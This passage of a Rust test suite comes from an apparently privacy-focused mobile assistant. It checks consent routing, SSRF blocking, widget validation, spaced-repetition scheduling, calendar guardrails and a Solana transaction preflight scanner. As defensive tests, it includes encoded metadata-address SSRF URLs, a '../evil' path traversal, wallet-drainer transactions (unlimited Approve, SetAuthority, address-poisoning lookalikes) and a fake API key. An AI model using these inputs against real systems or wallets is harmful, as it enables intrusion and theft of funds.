            assert_eq!(routed.tool, MobileToolName::RequestForegroundConsent);
            assert_ne!(
                routed.arguments["user_confirmed"],
                json!(true),
                "negated consent '{denied_phrase}' must not set user_confirmed=true"
            );
        }
        let allowed_routed =
            route_voice_intent_deterministic("Request permission for camera_optical, allow", &[]);
        assert_eq!(
            allowed_routed.tool,
            MobileToolName::RequestForegroundConsent
        );
        assert_eq!(allowed_routed.arguments["user_confirmed"], json!(true));

        // 2. Multi-param query SSRF blocked (?a=1&host=2852039166 and ?a=1&host=0xa9fea9fe).
        let mut ledger = PrivacyLedger::new(PrivacyMode::AllowPrivateLanPairing);
        for ssrf_query in [
            "http://192.168.1.10:8080/proxy?a=1&host=2852039166",
            "http://192.168.1.10:8080/proxy?a=1&host=0xa9fea9fe",
            "http://192.168.1.10:8080/proxy?a=1;host=0x7f000001",
        ] {
            assert!(
                check_ssrf_metadata_url(ssrf_query).is_some(),
                "multi-param SSRF query '{ssrf_query}' must be blocked"
            );
            assert!(
                scan_json_value_for_ssrf_metadata(&json!({ "endpoint_url": ssrf_query })).is_some(),
                "JSON scan must block '{ssrf_query}'"
            );
            assert!(
                ledger
                    .authorize_network_egress(ssrf_query, EgressPurpose::LanPairing)
                    .is_err(),
                "egress must block '{ssrf_query}'"
            );
        }
        // Benign numeric query params on private LAN endpoint remain allowed.
        assert!(
            check_ssrf_metadata_url("http://192.168.1.10:8080/v1/chat?a=1&limit=10").is_none(),
            "benign query params must not false-positive"
        );

        // 3. FFI CleanModelCache protects "boot-assistant" and "all" when functiongemma-270m-it is active.
        assert!(ffi::clean_model_target_matches_active(
            "boot-assistant",
            Some("functiongemma-270m-it"),
            None
        ));
        assert!(ffi::clean_model_target_matches_active(
            "all",
            Some("functiongemma-270m-it"),
            None
        ));
        assert!(!ffi::clean_model_target_matches_active(
            "unused",
            Some("functiongemma-270m-it"),
            None
        ));
        assert!(!ffi::clean_model_target_matches_active("all", None, None));

        let tmp = TestTempDir::new("ffi_clean_cache");
        let dir = CString::new(tmp.path().to_str().unwrap()).unwrap();
        let key = [0x55u8; 32];
        let handle = unsafe { ffi::sw_mobile_init(dir.as_ptr(), key.as_ptr(), 32, 0) };
        assert!(!handle.is_null());
        unsafe {
            ffi::sw_mobile_set_active_models_for_test(handle, Some("functiongemma-270m-it"), None);
        }

        for blocked_cmd in [
            "Clean model cache boot-assistant",
            "Clean model cache gemma",
            "Clean model cache all",
        ] {
            let cmd_c = CString::new(blocked_cmd).unwrap();
            let resp = take_c_json(unsafe {
                ffi::sw_mobile_voice_command(
                    handle,
                    cmd_c.as_ptr(),
                    ptr::null(),
                    None,
                    ptr::null_mut(),
                )
            });
            assert_eq!(
                resp["ok"], false,
                "FFI CleanModelCache must refuse '{blocked_cmd}' while functiongemma-270m-it is active: {resp}"
            );
        }

        for allowed_cmd in ["Clean model cache unused", "Clean model cache lfm3"] {
            let cmd_c = CString::new(allowed_cmd).unwrap();
            let resp = take_c_json(unsafe {
                ffi::sw_mobile_voice_command(
                    handle,
                    cmd_c.as_ptr(),
                    ptr::null(),
                    None,
                    ptr::null_mut(),
                )
            });
            assert_eq!(
                resp["ok"], true,
                "FFI CleanModelCache should allow '{allowed_cmd}' when only router is active: {resp}"
            );
        }

        unsafe { ffi::sw_mobile_destroy(handle) };
    }

    #[test]
    fn top100_new_widgets_validate_normalize_and_render_runtime_state() {
        // 1. Grammar normalizer fills benign defaults for SuggestionChips, KanbanBoard, and FlashcardDeck.
        let raw_val = json!({
            "id": "study_sprint_board",
            "title": "Study Sprint & Drills",
            "swl_workflow": {
                "actions": [
                    {
                        "type": "AppendRecord",
                        "id": "add_card",
                        "collection": "cards",
                        "fields": ["title", "status", "front", "back"]
                    },
                    {
                        "type": "UpdateRecord",
                        "id": "grade_card",
                        "collection": "cards",
                        "key_field": "id",
                        "fields": ["status", "stability_days", "difficulty", "due_day"]
                    },
                    {
                        "type": "SpeakText",
                        "id": "say_chip",
                        "template": "Ready for review."
                    }
                ]
            },
            "ui_tree": {
                "type": "VStack",
                "id": "root",
                "children": [
                    {
                        "type": "SuggestionChips",
                        "id": "chips",
                        "source_key": "proactive_chips",
                        "max_chips": 2,
                        "action_id": "say_chip"
                    },
                    {
                        "type": "KanbanBoard",
                        "id": "board",
                        "collection": "cards",
                        "title_field": "title",
                        "status_field": "status",
                        "columns": [],
                        "move_action_id": "grade_card",
                        "add_action_id": "add_card"
                    },
                    {
                        "type": "FlashcardDeck",
                        "id": "deck",
                        "collection": "cards",
                        "front_field": "front",
                        "back_field": "back",
                        "review_action_id": "grade_card"
                    }
                ]
            }
        });

        let normalized = normalize_lfm3_bundle_json(&raw_val, TIER2_BUILDER_MODEL_ID, None);
        let bundle: MicroAppBundle =
            serde_json::from_value(normalized).expect("normalized bundle deserializes");
        validate_micro_app_bundle(&bundle, PrivacyMode::SovereignDeviceOnly)
            .expect("normalized Top-100 widgets must validate");

        // 2. Runtime rendering initializes `collections["cards"]` and `state_values["proactive_chips"]`.
        let tmp = TestTempDir::new("top100_widgets_runtime");
        let key = EncryptedVault::generate_device_key();
        let vault = EncryptedVault::open_with_zeroizing_key(tmp.path(), key).expect("open vault");
        vault
            .save_bundle(&bundle, PrivacyMode::SovereignDeviceOnly)
            .expect("save bundle");

        let mut inputs = std::collections::BTreeMap::new();
        inputs.insert("title".into(), json!("FSRS-5 Review"));
        inputs.insert("status".into(), json!("To Do"));
        inputs.insert(
            "front".into(),
            json!("What does FSRS-5 factor 19/81 guarantee?"),
        );
        inputs.insert("back".into(), json!("I(S, 0.9) == S"));
        let res = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "add_card".into(),
                inputs,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("append flashcard/kanban record");

        assert_eq!(res.rendered_state.record_counts["cards"], 1);
        assert_eq!(res.rendered_state.collections["cards"].len(), 1);
        assert_eq!(
            res.rendered_state.state_values["proactive_chips"],
            json!([])
        );

        // 3. Invalid widget bounds are strictly rejected.
        let mut bad_chips = bundle.clone();
        bad_chips.ui_tree = UiNode::SuggestionChips {
            id: "bad_chips".into(),
            title: None,
            source_key: "chips".into(),
            max_chips: 99,
            action_id: None,
        };
        assert!(matches!(
            validate_micro_app_bundle(&bad_chips, PrivacyMode::SovereignDeviceOnly),
            Err(MicroAppError::InvalidField { .. })
        ));

        let mut bad_kanban = bundle.clone();
        bad_kanban.ui_tree = UiNode::KanbanBoard {
            id: "bad_kb".into(),
            title: None,
            collection: "cards".into(),
            title_field: "title".into(),
            status_field: "status".into(),
            columns: vec![],
            move_action_id: None,
            add_action_id: None,
        };
        assert!(matches!(
            validate_micro_app_bundle(&bad_kanban, PrivacyMode::SovereignDeviceOnly),
            Err(MicroAppError::InvalidField { .. })
        ));

        let mut bad_deck = bundle;
        bad_deck.ui_tree = UiNode::FlashcardDeck {
            id: "bad_fc".into(),
            title: None,
            collection: "../evil".into(),
            front_field: "front".into(),
            back_field: "back".into(),
            stability_field: "stability_days".into(),
            difficulty_field: "difficulty".into(),
            due_field: "due_day".into(),
            review_action_id: None,
        };
        assert!(matches!(
            validate_micro_app_bundle(&bad_deck, PrivacyMode::SovereignDeviceOnly),
            Err(MicroAppError::SecurityViolation { .. })
        ));
    }

    #[test]
    fn fsrs5_scheduler_is_deterministic_monotonic_and_handles_lapses() {
        assert!(FsrsGrade::try_from(0).is_err());
        assert!(FsrsGrade::try_from(5).is_err());
        assert_eq!(FsrsGrade::try_from(3).unwrap(), FsrsGrade::Good);

        // At desired_retention = 0.9, I(S, 0.9) == S.
        let i_eq_s = fsrs5_next_interval_days(12.5, 0.9);
        assert!(
            (i_eq_s - 12.5).abs() < 1e-9,
            "expected interval == stability at R=0.9, got {i_eq_s}"
        );

        // Initial reviews across grades 1..=4 are strictly monotonic in stability & interval.
        let init_outcomes: Vec<Fsrs5ReviewOutcome> = [
            FsrsGrade::Again,
            FsrsGrade::Hard,
            FsrsGrade::Good,
            FsrsGrade::Easy,
        ]
        .into_iter()
        .map(|g| fsrs5_review(None, 0.0, g, 0.9))
        .collect();

        for w in init_outcomes.windows(2) {
            assert!(
                w[0].next_state.stability_days < w[1].next_state.stability_days,
                "initial stability must grow monotonically across grades"
            );
            assert!(
                w[0].interval_days <= w[1].interval_days,
                "initial interval must grow monotonically across grades"
            );
        }
        assert_eq!(init_outcomes[0].next_state.lapses, 1);
        assert_eq!(init_outcomes[2].next_state.lapses, 0);
        assert!(init_outcomes[0].interval_days <= 1.0);

        // Deterministic replay check.
        let good_first = fsrs5_review(None, 0.0, FsrsGrade::Good, 0.9);
        let good_replay = fsrs5_review(None, 0.0, FsrsGrade::Good, 0.9);
        assert_eq!(good_first, good_replay);

        // Subsequent reviews after elapsed_days = 3.0: Hard < Good < Easy, and Again reduces stability & caps interval <= 1.0.
        let state = good_first.next_state;
        let r_3d = fsrs5_retrievability(3.0, state.stability_days);
        assert!(r_3d > 0.85 && r_3d < 0.95);

        let sub_again = fsrs5_review(Some(state), 3.0, FsrsGrade::Again, 0.9);
        let sub_hard = fsrs5_review(Some(state), 3.0, FsrsGrade::Hard, 0.9);
        let sub_good = fsrs5_review(Some(state), 3.0, FsrsGrade::Good, 0.9);
        let sub_easy = fsrs5_review(Some(state), 3.0, FsrsGrade::Easy, 0.9);

        assert!(sub_again.next_state.stability_days <= state.stability_days);
        assert!(sub_again.interval_days <= 1.0);
        assert_eq!(sub_again.next_state.lapses, 1);
        assert_eq!(sub_again.next_state.reps, 2);

        assert!(sub_hard.next_state.stability_days < sub_good.next_state.stability_days);
        assert!(sub_good.next_state.stability_days < sub_easy.next_state.stability_days);
        assert!(sub_hard.interval_days < sub_good.interval_days);
        assert!(sub_good.interval_days < sub_easy.interval_days);
        assert!(sub_good.scheduled_days > good_first.scheduled_days);
    }

    #[test]
    fn no_time_overlap_guardrail_enforces_half_open_intervals_and_self_updates() {
        let bundle = MicroAppBundle {
            id: "agenda_no_overlap".into(),
            title: "Daily Agenda".into(),
            version: 1,
            description: "Calendar blocks with NoTimeOverlap guardrail.".into(),
            accent_hex: None,
            swl_workflow: SwlMobileWorkflow {
                name: "agenda_wf".into(),
                triggers: vec![],
                actions: vec![
                    SwlAction::AppendRecord {
                        id: "add_event".into(),
                        collection: "events".into(),
                        fields: vec!["title".into(), "start_at".into(), "end_at".into()],
                    },
                    SwlAction::UpdateRecord {
                        id: "move_event".into(),
                        collection: "events".into(),
                        key_field: "id".into(),
                        fields: vec!["title".into(), "start_at".into(), "end_at".into()],
                    },
                ],
                guardrails: vec![
                    GuardrailRule {
                        id: "gr_airgap".into(),
                        description: "Zero egress".into(),
                        check: GuardrailCheck::ForbidNetworkEgress,
                    },
                    GuardrailRule {
                        id: "gr_local".into(),
                        description: "Local only".into(),
                        check: GuardrailCheck::RequireLocalStorageOnly,
                    },
                    GuardrailRule {
                        id: "gr_no_overlap".into(),
                        description: "Prevent double-booked calendar slots".into(),
                        check: GuardrailCheck::NoTimeOverlap {
                            collection: "events".into(),
                            start_field: "start_at".into(),
                            end_field: "end_at".into(),
                        },
                    },
                ],
            },
            ui_tree: UiNode::VStack {
                id: "root".into(),
                spacing: Some(8),
                children: vec![UiNode::Text {
                    id: "hdr".into(),
                    content: "Agenda".into(),
                    style: Some("headline".into()),
                }],
            },
            created_by_model: TIER2_BUILDER_MODEL_ID.into(),
            kv_precision: MOBILE_KV_PRECISION.into(),
        };

        validate_micro_app_bundle(&bundle, PrivacyMode::SovereignDeviceOnly)
            .expect("NoTimeOverlap bundle validates");

        let tmp = TestTempDir::new("no_time_overlap");
        let key = EncryptedVault::generate_device_key();
        let vault = EncryptedVault::open_with_zeroizing_key(tmp.path(), key).expect("open vault");
        vault
            .save_bundle(&bundle, PrivacyMode::SovereignDeviceOnly)
            .expect("save bundle");

        // 1. Add 14:00..15:00 slot.
        let mut slot1 = std::collections::BTreeMap::new();
        slot1.insert("id".into(), json!("ev1"));
        slot1.insert("title".into(), json!("Standup"));
        slot1.insert("start_at".into(), json!("2026-12-10T14:00:00Z"));
        slot1.insert("end_at".into(), json!("2026-12-10T15:00:00Z"));
        execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "add_event".into(),
                inputs: slot1,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("first slot succeeds");

        // 2. Overlapping 14:30..15:30 slot rejected both via runtime and vault.append_record.
        let mut overlap = std::collections::BTreeMap::new();
        overlap.insert("id".into(), json!("ev_bad"));
        overlap.insert("title".into(), json!("Conflict"));
        overlap.insert("start_at".into(), json!("2026-12-10T14:30:00Z"));
        overlap.insert("end_at".into(), json!("2026-12-10T15:30:00Z"));
        let err = execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "add_event".into(),
                inputs: overlap,
                search_query: None,
                active_tab: None,
            },
        )
        .expect_err("overlapping interval must be rejected");
        assert!(matches!(
            err,
            RuntimeError::MicroApp(MicroAppError::GuardrailRejected { .. })
        ));

        let vault_overlap_err = vault
            .append_record(
                &bundle.id,
                "events",
                json!({
                    "id": "ev_vault_bad",
                    "title": "Vault Conflict",
                    "start_at": "2026-12-10T14:15:00Z",
                    "end_at": "2026-12-10T14:45:00Z"
                }),
            )
            .expect_err("vault.append_record must also enforce NoTimeOverlap");
        assert!(matches!(
            vault_overlap_err,
            VaultError::InvalidAppId(MicroAppError::GuardrailRejected { .. })
        ));

        // 3. Invalid end <= start rejected.
        let mut invalid_range = std::collections::BTreeMap::new();
        invalid_range.insert("id".into(), json!("ev_inv"));
        invalid_range.insert("title".into(), json!("Zero-length"));
        invalid_range.insert("start_at".into(), json!("2026-12-10T16:00:00Z"));
        invalid_range.insert("end_at".into(), json!("2026-12-10T16:00:00Z"));
        assert!(execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "add_event".into(),
                inputs: invalid_range,
                search_query: None,
                active_tab: None,
            },
        )
        .is_err());

        // 4. Exact back-to-back 15:00..16:00 slot allowed under half-open [start, end).
        let mut slot2 = std::collections::BTreeMap::new();
        slot2.insert("id".into(), json!("ev2"));
        slot2.insert("title".into(), json!("Design Review"));
        slot2.insert("start_at".into(), json!("2026-12-10T15:00:00Z"));
        slot2.insert("end_at".into(), json!("2026-12-10T16:00:00Z"));
        execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "add_event".into(),
                inputs: slot2,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("exact back-to-back [14:00,15:00) + [15:00,16:00) must succeed");

        // 5. Self-update shifting ev1 slightly earlier (13:45..14:45) allowed via skip_index;
        //    shifting ev1 into ev2 (14:30..15:30) rejected!
        let mut self_shift_ok = std::collections::BTreeMap::new();
        self_shift_ok.insert("id".into(), json!("ev1"));
        self_shift_ok.insert("start_at".into(), json!("2026-12-10T13:45:00Z"));
        self_shift_ok.insert("end_at".into(), json!("2026-12-10T14:45:00Z"));
        execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "move_event".into(),
                inputs: self_shift_ok,
                search_query: None,
                active_tab: None,
            },
        )
        .expect("self-update without colliding with ev2 must succeed");

        let mut self_shift_bad = std::collections::BTreeMap::new();
        self_shift_bad.insert("id".into(), json!("ev1"));
        self_shift_bad.insert("start_at".into(), json!("2026-12-10T14:30:00Z"));
        self_shift_bad.insert("end_at".into(), json!("2026-12-10T15:30:00Z"));
        assert!(execute_action(
            &vault,
            &bundle,
            &ActionDispatchRequest {
                action_id: "move_event".into(),
                inputs: self_shift_bad,
                search_query: None,
                active_tab: None,
            },
        )
        .is_err());

        // 6. Verify HH:MM and numeric Unix timestamps also work directly with evaluate_guardrails_with_records.
        let mut hhmm_cand = serde_json::Map::new();
        hhmm_cand.insert("start_at".into(), json!("09:30"));
        hhmm_cand.insert("end_at".into(), json!("10:30"));
        let existing = vec![json!({"start_at": "09:00", "end_at": "10:00"})];
        assert!(evaluate_guardrails_with_records(
            &bundle.swl_workflow,
            "events",
            &hhmm_cand,
            &existing,
            None,
        )
        .is_err());

        let mut unix_cand = serde_json::Map::new();
        unix_cand.insert("start_at".into(), json!(1_700_003_600));
        unix_cand.insert("end_at".into(), json!(1_700_007_200));
        let unix_existing = vec![json!({"start_at": 1_700_000_000, "end_at": 1_700_003_600})];
        evaluate_guardrails_with_records(
            &bundle.swl_workflow,
            "events",
            &unix_cand,
            &unix_existing,
            None,
        )
        .expect("back-to-back unix intervals allowed");
    }

    fn build_raw_solana_tx_bytes(
        keys: &[[u8; 32]],
        instructions: &[(u8, &[u8], &[u8])],
    ) -> Vec<u8> {
        let mut out = Vec::new();
        // 1 signature + 64-byte signature
        out.push(1u8);
        out.extend_from_slice(&[0xAAu8; 64]);
        // Legacy header: 1 required sig, 0 ro signed, 1 ro unsigned
        out.push(1u8);
        out.push(0u8);
        out.push(1u8);
        // Static account keys
        out.push(keys.len() as u8);
        for k in keys {
            out.extend_from_slice(k);
        }
        // Recent blockhash (32 bytes)
        out.extend_from_slice(&[0x11u8; 32]);
        // Compiled instructions
        out.push(instructions.len() as u8);
        for (prog_idx, acct_idxs, data) in instructions {
            out.push(*prog_idx);
            out.push(acct_idxs.len() as u8);
            out.extend_from_slice(acct_idxs);
            out.push(data.len() as u8);
            out.extend_from_slice(data);
        }
        out
    }

    fn encode_b64_for_test(bytes: &[u8]) -> String {
        const TABLE: &[u8; 64] =
            b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for chunk in bytes.chunks(3) {
            let b0 = chunk[0] as u32;
            let b1 = if chunk.len() > 1 { chunk[1] as u32 } else { 0 };
            let b2 = if chunk.len() > 2 { chunk[2] as u32 } else { 0 };
            let triple = (b0 << 16) | (b1 << 8) | b2;
            out.push(TABLE[((triple >> 18) & 0x3f) as usize] as char);
            out.push(TABLE[((triple >> 12) & 0x3f) as usize] as char);
            out.push(if chunk.len() > 1 {
                TABLE[((triple >> 6) & 0x3f) as usize] as char
            } else {
                '='
            });
            out.push(if chunk.len() > 2 {
                TABLE[(triple & 0x3f) as usize] as char
            } else {
                '='
            });
        }
        out
    }

    #[test]
    fn seeker_tx_preflight_detects_hijacks_drainers_lookalikes_and_safe_transfers() {
        let mut alice_bytes = [0x22u8; 32];
        alice_bytes[0] = 0x31;
        let mut bob_bytes = [0x44u8; 32];
        bob_bytes[0] = 0x51;
        let alice = encode_base58(&alice_bytes);
        let bob = encode_base58(&bob_bytes);
        let mut poison_chars: Vec<u8> = bob.as_bytes().to_vec();
        poison_chars[18] = if poison_chars[18] == b'A' { b'B' } else { b'A' };
        poison_chars[19] = if poison_chars[19] == b'C' { b'D' } else { b'C' };
        let bob_poison = String::from_utf8(poison_chars).unwrap();
        assert!(is_valid_base58_pubkey(&alice));
        assert!(is_valid_base58_pubkey(&bob));
        assert!(is_valid_base58_pubkey(&bob_poison));
        assert_ne!(bob, bob_poison);

        // 1. Clean 10 USDC transfer -> Safe, haptic_trigger == None.
        let safe_report = seeker_tx_preflight(&SeekerTxPreflightRequest {
            instructions: vec![SolanaInstructionInput {
                program_id: SPL_TOKEN_PROGRAM_ID.into(),
                instruction_kind: Some("Transfer".into()),
                accounts: vec![alice.clone(), bob.clone()],
                amount: Some(10_000_000),
                destination: Some(bob.clone()),
                ..Default::default()
            }],
            expected_recipient: Some(bob.clone()),
            ..Default::default()
        });
        assert_eq!(safe_report.risk_level, PreflightRiskLevel::Safe);
        assert_eq!(safe_report.verdict, "safe");
        assert!(!safe_report.requires_explicit_block);
        assert!(safe_report.haptic_trigger.is_none());
        assert!(safe_report.findings.is_empty());

        // 2. Bundled SPL SetAuthority -> Block + warning_double haptic.
        let set_auth_report = seeker_tx_preflight(&SeekerTxPreflightRequest {
            instructions: vec![
                SolanaInstructionInput {
                    program_id: SPL_TOKEN_PROGRAM_ID.into(),
                    instruction_kind: Some("Transfer".into()),
                    accounts: vec![alice.clone(), bob.clone()],
                    amount: Some(10_000_000),
                    ..Default::default()
                },
                SolanaInstructionInput {
                    program_id: SPL_TOKEN_PROGRAM_ID.into(),
                    instruction_kind: Some("SetAuthority".into()),
                    accounts: vec![alice.clone()],
                    new_authority: Some(bob_poison.clone()),
                    ..Default::default()
                },
            ],
            ..Default::default()
        });
        assert_eq!(set_auth_report.risk_level, PreflightRiskLevel::Block);
        assert!(set_auth_report.requires_explicit_block);
        assert_eq!(
            set_auth_report
                .haptic_trigger
                .as_ref()
                .map(|h| h.pattern.as_str()),
            Some("warning_double")
        );
        assert!(set_auth_report
            .findings
            .iter()
            .any(|f| f.code == PreflightFindingCode::BundledSetAuthority));

        // 3. Bundled System Program Assign -> Block + warning_double haptic.
        let assign_report = seeker_tx_preflight(&SeekerTxPreflightRequest {
            instructions: vec![SolanaInstructionInput {
                program_id: SYSTEM_PROGRAM_ID.into(),
                instruction_kind: Some("Assign".into()),
                accounts: vec![alice.clone()],
                new_owner: Some(bob_poison.clone()),
                ..Default::default()
            }],
            ..Default::default()
        });
        assert_eq!(assign_report.risk_level, PreflightRiskLevel::Block);
        assert_eq!(
            assign_report
                .haptic_trigger
                .as_ref()
                .map(|h| h.pattern.as_str()),
            Some("warning_double")
        );
        assert!(assign_report
            .findings
            .iter()
            .any(|f| f.code == PreflightFindingCode::BundledSystemAssign));

        // 4. Excessive (non-unlimited) Approve -> Warn + warning_double haptic.
        let warn_report = seeker_tx_preflight(&SeekerTxPreflightRequest {
            instructions: vec![SolanaInstructionInput {
                program_id: SPL_TOKEN_2022_PROGRAM_ID.into(),
                instruction_kind: Some("ApproveChecked".into()),
                accounts: vec![alice.clone()],
                amount: Some(500_000),
                ..Default::default()
            }],
            max_safe_allowance: Some(100_000),
            ..Default::default()
        });
        assert_eq!(warn_report.risk_level, PreflightRiskLevel::Warn);
        assert!(!warn_report.requires_explicit_block);
        assert_eq!(
            warn_report
                .haptic_trigger
                .as_ref()
                .map(|h| h.pattern.as_str()),
            Some("warning_double")
        );
        assert!(warn_report
            .findings
            .iter()
            .any(|f| f.code == PreflightFindingCode::ExcessiveTokenAllowance));

        // 5. Lookalike address poisoning -> Block + warning_double haptic.
        let poison_report = seeker_tx_preflight(&SeekerTxPreflightRequest {
            instructions: vec![SolanaInstructionInput {
                program_id: SYSTEM_PROGRAM_ID.into(),
                instruction_kind: Some("Transfer".into()),
                accounts: vec![alice.clone(), bob_poison.clone()],
                destination: Some(bob_poison),
                amount: Some(1_000_000_000),
                ..Default::default()
            }],
            expected_recipient: Some(bob),
            ..Default::default()
        });
        assert_eq!(poison_report.risk_level, PreflightRiskLevel::Block);
        assert_eq!(
            poison_report
                .haptic_trigger
                .as_ref()
                .map(|h| h.pattern.as_str()),
            Some("warning_double")
        );
        assert!(poison_report
            .findings
            .iter()
            .any(|f| f.code == PreflightFindingCode::AddressPoisoningLookalike));

        // 6. Raw wire Solana transaction (Base64 & Hex) containing SetAuthority + Approve(u64::MAX).
        let token_key_bytes: [u8; 32] = decode_base58(SPL_TOKEN_PROGRAM_ID)
            .unwrap()
            .try_into()
            .unwrap();
        let mut approve_data = vec![4u8]; // SPL Token Approve opcode
        approve_data.extend_from_slice(&u64::MAX.to_le_bytes());
        let set_auth_data = vec![6u8, 0u8, 1u8]; // SPL Token SetAuthority opcode 6

        let wire_bytes = build_raw_solana_tx_bytes(
            &[alice_bytes, token_key_bytes],
            &[(1u8, &[0u8], &approve_data), (1u8, &[0u8], &set_auth_data)],
        );
        let raw_b64_report = seeker_tx_preflight(&SeekerTxPreflightRequest {
            raw_tx_base64: Some(encode_b64_for_test(&wire_bytes)),
            ..Default::default()
        });
        assert_eq!(raw_b64_report.risk_level, PreflightRiskLevel::Block);
        assert_eq!(raw_b64_report.decoded_instruction_count, 2);
        assert!(raw_b64_report
            .findings
            .iter()
            .any(|f| f.code == PreflightFindingCode::UnlimitedTokenApprove));
        assert!(raw_b64_report
            .findings
            .iter()
            .any(|f| f.code == PreflightFindingCode::BundledSetAuthority));
        assert_eq!(
            raw_b64_report
                .haptic_trigger
                .as_ref()
                .map(|h| h.pattern.as_str()),
            Some("warning_double")
        );

        let raw_hex_report = seeker_tx_preflight(&SeekerTxPreflightRequest {
            raw_tx_hex: Some(hex::encode(&wire_bytes)),
            ..Default::default()
        });
        assert_eq!(raw_hex_report.risk_level, PreflightRiskLevel::Block);
        assert_eq!(raw_hex_report.decoded_instruction_count, 2);

        // 7. Malformed raw bytes fail closed as Block.
        let bad_raw = seeker_tx_preflight(&SeekerTxPreflightRequest {
            raw_tx_hex: Some("deadbeef".into()),
            ..Default::default()
        });
        assert_eq!(bad_raw.risk_level, PreflightRiskLevel::Block);
        assert!(bad_raw
            .findings
            .iter()
            .any(|f| f.code == PreflightFindingCode::MalformedTransaction));
        assert_eq!(
            bad_raw.haptic_trigger.as_ref().map(|h| h.pattern.as_str()),
            Some("warning_double")
        );

        // 8. Tool schema validity.
        let schema = seeker_tx_preflight_tool_schema();
        assert_eq!(schema["function"]["name"], "seeker_tx_preflight");
        assert!(schema["function"]["parameters"]["properties"]["raw_tx_base64"].is_object());

        // 9. Top-level airlock_sanitize_outbound_share re-export and schema check.
        let airlock = airlock_sanitize_outbound_share(&AirlockShareRequest::from_text(
            "Share https://example.com/item?igsh=abc123&utm_campaign=launch GPS: 37.7749, -122.4194",
        ));
        assert!(!airlock.blocked);
        assert!(airlock.modified);
        assert_eq!(airlock.gps_tags_remaining, 0);
        assert_eq!(airlock.url_trackers_stripped, 2);
        assert!(airlock.sanitized_text.contains("https://example.com/item"));
        assert!(!airlock.sanitized_text.contains("igsh="));
        assert!(!airlock.sanitized_text.contains("37.7749"));

        let airlock_schema = airlock_sanitize_outbound_share_tool_schema();
        assert_eq!(
            airlock_schema["function"]["name"],
            "airlock_sanitize_outbound_share"
        );
    }

    #[test]
    fn ffi_airlock_seeker_preflight_and_sovereign_mesh_exports_roundtrip() {
        // 1. sw_mobile_airlock_sanitize_outbound_share scrubs trackers + PII and blocks secrets.
        let clean_req = CString::new(
            json!({
                "text": "Check https://example.com/post?utm_source=feed&fbclid=xyz contact alice@example.com",
            })
            .to_string(),
        )
        .unwrap();
        let clean_out = take_c_json(unsafe {
            ffi::sw_mobile_airlock_sanitize_outbound_share(clean_req.as_ptr())
        });
        assert_eq!(clean_out["ok"], true);
        assert_eq!(clean_out["blocked"], false);
        assert_eq!(clean_out["modified"], true);
        assert!(clean_out["url_trackers_stripped"].as_u64().unwrap_or(0) >= 2);
        assert!(clean_out["pii_redacted"].as_u64().unwrap_or(0) >= 1);
        assert!(!clean_out["sanitized_text"]
            .as_str()
            .unwrap()
            .contains("alice@example.com"));

        let secret_req = CString::new(
            json!({
                "text": "OPENAI_API_KEY=sk-proj-1234567890abcdefghijklmnopqrstuvwxyz1234",
            })
            .to_string(),
        )
        .unwrap();
        let secret_out = take_c_json(unsafe {
            ffi::sw_mobile_airlock_sanitize_outbound_share(secret_req.as_ptr())
        });
        assert_eq!(secret_out["ok"], true);
        assert_eq!(secret_out["blocked"], true);

        // 2. sw_mobile_seeker_tx_preflight blocks unlimited SPL token Approve drainer.
        let tx_req = CString::new(
            json!({
                "instructions": [{
                    "program_id": SPL_TOKEN_PROGRAM_ID,
                    "instruction_kind": "Approve",
                    "accounts": [
                        "4fYNw3dojWmQ4dXtSGE9epjRGy9pFSx62YypT7avPYvA",
                        "8qbHbw2BbbTHBW1sbeqakYXVKRQM8Ne7pLK7m6CVfeR2"
                    ],
                    "amount": u64::MAX
                }]
            })
            .to_string(),
        )
        .unwrap();
        let tx_out = take_c_json(unsafe { ffi::sw_mobile_seeker_tx_preflight(tx_req.as_ptr()) });
        assert_eq!(tx_out["ok"], true);
        assert_eq!(tx_out["verdict"], "block");
        assert_eq!(tx_out["requires_explicit_block"], true);

        // 3. sw_mobile_mesh_parse_pairing_uri, sw_mobile_pair_lan_node & sw_mobile_decide_remote_approval.
        let desktop_pk = ed25519_public_key(&[0x22u8; 32]);
        let secret = *b"12345678901234567890123456789012";
        let uri = MeshPairingUri::new("http://192.168.1.42:7777", desktop_pk, secret).expect("uri");
        let uri_cstr = CString::new(uri.format_uri()).unwrap();
        let parsed_uri = take_c_json(unsafe {
            ffi::sw_mobile_mesh_parse_pairing_uri(uri_cstr.as_ptr(), 1_234_567_890_000)
        });
        assert_eq!(parsed_uri["ok"], true);
        assert_eq!(parsed_uri["totp_code"], "819424");
        assert_eq!(parsed_uri["fingerprint_verified"], true);

        let tmp = TestTempDir::new("ffi_mesh_lan");
        let vault_cstr = CString::new(tmp.path().to_str().unwrap()).unwrap();
        let key = [0x51u8; 32];

        // Air-gapped handle (mode 0) must block LAN pairing fail-closed.
        let airgap_handle =
            unsafe { ffi::sw_mobile_init(vault_cstr.as_ptr(), key.as_ptr(), 32, 0) };
        assert!(!airgap_handle.is_null());
        let pair_req_cstr = CString::new(
            json!({
                "pairing_uri": uri.format_uri(),
                "device_id": "seeker-01",
                "device_name": "Solana Seeker",
                "platform": "seeker",
                "timestamp_ms": 1_234_567_890_000u64,
            })
            .to_string(),
        )
        .unwrap();
        let blocked_pair = take_c_json(unsafe {
            ffi::sw_mobile_pair_lan_node(airgap_handle, pair_req_cstr.as_ptr())
        });
        assert_eq!(blocked_pair["ok"], false);
        unsafe { ffi::sw_mobile_destroy(airgap_handle) };

        // LAN-enabled handle (mode 1) signs valid HMAC + TOTP + Ed25519 handshake and remote approval.
        let lan_handle = unsafe { ffi::sw_mobile_init(vault_cstr.as_ptr(), key.as_ptr(), 32, 1) };
        assert!(!lan_handle.is_null());
        let ok_pair = take_c_json(unsafe {
            ffi::sw_mobile_pair_lan_node(lan_handle, pair_req_cstr.as_ptr())
        });
        assert_eq!(ok_pair["ok"], true);
        assert_eq!(ok_pair["totp_code"], "819424");
